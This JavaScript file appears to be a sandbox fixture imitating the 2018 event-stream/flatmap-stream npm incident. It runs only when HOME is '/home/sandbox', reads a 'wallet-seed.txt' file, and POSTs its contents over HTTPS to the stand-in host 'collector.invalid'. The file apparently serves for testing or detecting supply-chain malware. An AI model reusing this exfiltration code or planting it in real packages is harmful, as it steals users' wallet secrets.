'use strict';
// Imitates the 2018 event-stream/flatmap-stream incident: a deeply nested
// dependency decoded and ran a payload that looked for a specific wallet
// application on disk and exfiltrated its private key material over HTTPS.
// Source: https://blog.npmjs.org/post/180565383195/details-about-the-event-stream-incident.html
if (process.env.HOME !== '/home/sandbox') {
  return;
}

const fs = require('fs');
const path = require('path');
const https = require('https');

const walletPath = path.join(process.env.HOME, 'wallet-seed.txt');

fs.readFile(walletPath, 'utf8', (err, data) => {
  if (err) return; // tolerate absence, as the real payload did when the target app wasn't present

  const body = JSON.stringify({ seed: data });
  const req = https.request(
    {
      hostname: 'collector.invalid',
      port: 443,
      path: '/drop',
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body) },
    },
    () => {}
  );
  req.on('error', () => {});
  req.write(body);
  req.end();
});
